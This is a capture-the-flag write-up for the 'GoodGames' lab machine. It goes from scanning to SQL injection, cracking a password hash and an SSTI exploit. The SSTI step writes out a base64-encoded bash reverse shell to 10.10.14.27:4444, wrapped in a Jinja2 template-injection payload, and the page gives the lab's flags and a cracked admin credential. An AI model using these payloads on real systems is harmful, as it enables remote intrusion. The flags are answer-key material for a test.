# GoodGames Machine 
![alt text](assets/image-10.png)
## Tools 
- Nmap 
- SQLmap 
- Burp Suite
## Vuln
- SQLi 
- SSTi 
- Docker Escape


## Skills 
- SQLi Exploit 
- Password Cracking 
- SSTi Exploit 
- Privilege Escalation

## Flags 
- User Flag: 18d9cc54f724b8a6e2fef05ba815e80f
- Root Flag: 7d6d47c72a31d2e9c8d3cc8dc6bd2290

# Practice
## Scanning 
<pre>
$ nmap -A -v 10.10.11.130 
</pre>
![alt text](assets/image.png)
## Attack
### Mapping Domain
<pre>
$ echo "10.10.11.130\tgoodgames.htb" | sudo tee -a /etc/hosts
</pre>
### Check SQLi
- Check Web
![alt text](assets/image-1.png)
- Check Request
![alt text](assets/image-2.png)
### SQLi Exploit 
#### Show Database
![alt text](assets/image-3.png)
#### Show Tables
![alt text](assets/image-4.png)
#### Get Data
![alt text](assets/image-5.png)
### Crack Password
<pre>
$ hashcat -m 0 -a 0 hash.txt /home/luke/Documents/rockyou.txt  --potfile-disable
</pre>
![alt text](assets/image-6.png)
=> admin:superadministrator
### Mapping subdomain
<pre>
$ echo "10.10.11.130\tinternal-administration.goodgames.htb" | sudo tee -a /etc/hosts
</pre>
### Check SSTi 
![alt text](assets/image-7.png)
### SSTi Exploit
<pre>
$ echo -ne "bash -i >& /dev/tcp/10.10.14.27/4444 0>&1" | base64
$ nc -lnvp 4444
</pre>
=> payload: {{config.__class__.__init__.__globals__['os'].popen('echo${IFS}YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4yNy80NDQ0IDA+JjE=${IFS}|base64${IFS}-d|bash').read()}}
### Connection and Find User Flag and Root FLag
![alt text](assets/image-8.png)

## Privilege Escalation
![alt text](assets/image-9.png)